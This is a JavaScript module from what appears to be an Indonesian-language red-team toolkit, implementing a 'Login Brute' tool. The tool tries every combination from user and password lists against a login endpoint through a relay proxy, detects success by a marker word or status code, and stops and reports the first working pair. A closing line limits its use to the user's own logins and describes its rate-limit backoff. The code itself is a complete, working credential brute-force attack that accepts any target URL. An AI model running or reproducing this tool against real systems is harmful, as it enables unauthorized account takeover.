import { h as T } from '../../core.js';
import { csvSederhana, unduh, laporanMarkdown } from '../../osint-net.js';

export const meta = {
  id: 'login-brute',
  name: 'Login Brute',
  cat: 'redteam',
  icon: '🔑',
  desc: 'Coba daftar user/password ke form login sendiri, sadar rate-limit dan bisa berhenti saat tembus.',
  keywords: 'brute,login,password,rate limit,credential,attack,bobol,redteam',
  since: '6.23.0',
  online: true,
};

export function render(root) {
  const inUrl = T.input('url', 'https://target-lu.com/api/login');
  const inMetode = T.select([['POST', 'POST'], ['GET', 'GET']], 'POST');
  const inBody = T.input('text', 'username={user}&password={pass}');
  inBody.value = 'username={user}&password={pass}';
  const inHeaderNama = T.input('text', 'Content-Type (kosongkan = form-urlencoded)');
  const taUser = T.ta(3, 'daftar user, satu per baris');
  const taPass = T.ta(3, 'daftar password, satu per baris');
  const inSukses = T.select([['bebas', 'deteksi: kata penanda sukses'], ['status', 'deteksi: status HTTP tertentu'], ['gagal', 'deteksi: kata penanda GAGAL']], 'bebas');
  const inPenanda = T.input('text', 'kata yang muncul HANYA saat berhasil (mis. "logout" atau "dashboard")');
  const inStatus = T.input('number', 'kode status sukses (mis. 302)');
  const inJeda = T.input('number', 'jeda antar percobaan (ms)');
  inJeda.value = '800';
  const inMaks = T.input('number', 'maksimal percobaan (0 = semua)');
  inMaks.value = '0';
  const inRelay = T.input('url', 'relay (wajib)');
  const status = T.el('<div class="hint" style="margin:6px 0 0;white-space:pre-line" aria-live="polite"></div>');
  const box = T.out();
  const btn = T.btn('Mulai tembak', jalan, true);
  const btnStop = T.btn('Berhenti', () => { if (jalanCtrl) jalanCtrl.abort(); }, false, true);
  const btnExport = T.btn('Ekspor', () => ekspor(), false, true);
  let hasil = null;
  let jalanCtrl = null;

  function relay() {
    const v = inRelay.value.trim() || (localStorage.getItem('osint.relay') || '');
    return v ? v.replace(/\/+$/, '') : null;
  }

  async function tembak(satu, dua, ctrl) {
    const r = relay();
    const isPost = inMetode.value === 'POST';
    const badan = inBody.value.replace(/\{user\}/g, encodeURIComponent(satu)).replace(/\{pass\}/g, encodeURIComponent(dua));
    let url = r + '?url=' + encodeURIComponent(inUrl.value.trim());
    if (isPost) url += '&method=POST&body=' + encodeURIComponent(badan);
    else if (badan) url += '&url=' + encodeURIComponent(inUrl.value.trim() + (inUrl.value.includes('?') ? '&' : '?') + badan);
    const c = ctrl || new AbortController();
    const t = setTimeout(() => c.abort(), 20000);
    try {
      const res = await fetch(url, { signal: c.signal });
      const teks = await res.text();
      clearTimeout(t);
      return { status: res.status, teks };
    } catch (e) {
      clearTimeout(t);
      return { status: 0, teks: '', galat: e && e.name === 'AbortError' ? 'timeout' : 'gagal' };
    }
  }

  function putusan(r) {
    const mode = inSukses.value;
    const penanda = inPenanda.value.trim();
    const kode = Number(inStatus.value);
    if (mode === 'status') return Number(r.status) === kode;
    if (mode === 'gagal') return penanda ? !(r.teks || '').includes(penanda) : false;
    return penanda ? (r.teks || '').includes(penanda) : false;
  }

  async function jalan() {
    if (!relay()) { T.notice(box, T.esc('Isi relay dulu.'), 'error'); return; }
    const users = taUser.value.split(/\n+/).map((s) => s.trim()).filter(Boolean);
    const pass = taPass.value.split(/\n+/).map((s) => s.trim()).filter(Boolean);
    if (!users.length || !pass.length) { T.notice(box, T.esc('Isi daftar user dan password.'), 'info'); return; }
    const mode = inSukses.value;
    if (mode !== 'status' && !inPenanda.value.trim()) {
      T.notice(box, T.esc('Isi kata penanda sukses/gagal — tanpa itu hasil tidak bisa dinilai.'), 'error');
      return;
    }
    try { localStorage.setItem('osint.relay', inRelay.value.trim()); } catch (e) { /* penuh */ }

    const jeda = Math.max(0, Number(inJeda.value) || 0);
    const maks = Number(inMaks.value) || 0;
    const pasangan = [];
    users.forEach((u) => pass.forEach((p) => pasangan.push([u, p])));
    const batas = maks > 0 ? pasangan.slice(0, maks) : pasangan;

    btn.disabled = true;
    btnStop.disabled = false;
    btnExport.disabled = true;
    T.hide(box);
    jalanCtrl = new AbortController();
    hasil = [];
    let tembus = null;
    let n = 0;

    try {
      for (const [u, p] of batas) {
        if (jalanCtrl.signal.aborted) break;
        n++;
        status.textContent = 'Tembak ' + n + '/' + batas.length + ': ' + u + ' / ' + p + (jeda ? ' (jeda ' + jeda + 'ms)' : '');
        const r = await tembak(u, p, jalanCtrl);
        const kena = r.status ? putusan(r) : false;
        hasil.push({ user: u, pass: p, status: r.status, kena, galat: r.galat || '' });
        if (kena) { tembus = { user: u, pass: p, status: r.status }; break; }
        /* 429/503: tunggu lebih lama, jangan menghajar server orang */
        if (r.status === 429 || r.status === 503) await new Promise((res) => setTimeout(res, Math.max(2000, jeda * 3)));
        else if (jeda) await new Promise((res) => setTimeout(res, jeda));
      }

      const rate = hasil.filter((h) => h.status === 429).length;
      T.show(box, '');
      box.appendChild(T.calcResult({
        big: tembus ? 'TEMBUS' : 'Belum tembus',
        label: tembus ? (tembus.user + ' : ' + tembus.pass) : hasil.length + ' percobaan selesai',
        rows: [
          ['Percobaan', String(hasil.length)],
          ['Kena rate limit', String(rate)],
          ['Status terakhir', String(hasil.length ? hasil[hasil.length - 1].status : '-')],
          ['Metode deteksi', inSukses.value],
        ],
        explain: tembus
          ? 'Kombinasi ini lolos penanda sukses. Simpan buktinya: status ' + tembus.status + ' dan respons yang memuat penanda.'
          : 'Tidak ada kombinasi yang cocok. Periksa penanda suksesnya — salah penanda = hasil tidak berarti.',
        note: 'Tool ini tidak menyimpan cookie sesi. Setelah tembus, login manual di browser untuk melihat apakah sesi bisa dipakai.',
      }));

      const t = T.el('<div style="margin-top:10px"></div>');
      t.innerHTML = hasil.slice(-40).map((h) => '<div style="display:flex;justify-content:space-between;padding:4px 0;border-bottom:1px solid var(--line);font-size:11.5px">'
        + '<span>' + T.esc(h.user) + ' : ' + T.esc(h.pass) + '</span>'
        + '<b style="color:' + (h.kena ? 'var(--ok)' : 'var(--mut)') + '">' + h.status + (h.kena ? ' ✅' : '') + '</b></div>').join('');
      box.appendChild(t);
      status.textContent = tembus ? 'TEMBUS: ' + tembus.user + ' / ' + tembus.pass : 'Selesai tanpa tembus.';
      btnExport.disabled = false;
    } catch (e) {
      T.notice(box, T.esc('Gagal: ' + ((e && e.message) || 'tidak diketahui')), 'error');
      status.textContent = '';
    } finally {
      jalanCtrl = null;
      btn.disabled = false;
      btnStop.disabled = true;
    }
  }

  function ekspor() {
    if (!hasil) return;
    const baris = hasil.map((h) => [h.user, h.pass, h.status, h.kena ? 'KENA' : '', h.galat]);
    unduh(csvSederhana(['user', 'pass', 'status', 'hasil', 'galat'], baris), 'login-brute.csv', 'text/csv');
    unduh(laporanMarkdown('Uji login', [
      { judul: 'Ringkasan', baris: ['Percobaan: ' + hasil.length, 'Tembus: ' + hasil.filter((h) => h.kena).length] },
      { judul: 'Detail', tabel: [['user', 'pass', 'status', 'hasil'], ...baris] },
    ]), 'login-brute.md', 'text/markdown');
    status.textContent = 'CSV + MD diunduh.';
  }

  let r = '';
  try { r = localStorage.getItem('osint.relay') || ''; } catch (e) { r = ''; }
  inRelay.value = r;

  root.appendChild(T.row(btn, btnStop, btnExport));
  root.appendChild(status);
  root.appendChild(T.field('URL login', inUrl, 'Endpoint yang memproses login — bukan halaman form.'));
  root.appendChild(T.field('Metode', inMetode, 'Umumnya POST.'));
  root.appendChild(T.field('Body / query', inBody, 'Pakai {user} dan {pass} sebagai penanda posisi.'));
  root.appendChild(T.field('User', taUser, 'Satu per baris.'));
  root.appendChild(T.field('Password', taPass, 'Satu per baris. Kombinasi = user × pass.'));
  root.appendChild(T.field('Deteksi', inSukses, 'Cara menentukan percobaan berhasil.'));
  root.appendChild(T.field('Kata penanda', inPenanda, 'Contoh: "logout", "dashboard", atau pesan sukses API.'));
  root.appendChild(T.field('Status sukses', inStatus, 'Kalau deteksi = status HTTP.'));
  root.appendChild(T.field('Jeda (ms)', inJeda, 'Naikkan kalau target punya rate limit. Tool otomatis melipatgandakan jeda saat kena 429.'));
  root.appendChild(T.field('Maksimal percobaan', inMaks, '0 = semua kombinasi.'));
  root.appendChild(T.field('Relay', inRelay, 'Wajib. Worker dengan CLONE_ALL=1 + dukungan POST.'));
  root.appendChild(box);
  root.appendChild(T.el('<p class="hint" style="margin-top:14px;line-height:1.6">Hanya untuk login milik sendiri. Tool ini sopan: jeda dihormati, 429 bikin makin lambat, dan berhenti begitu satu kombinasi tembus.</p>'));
}
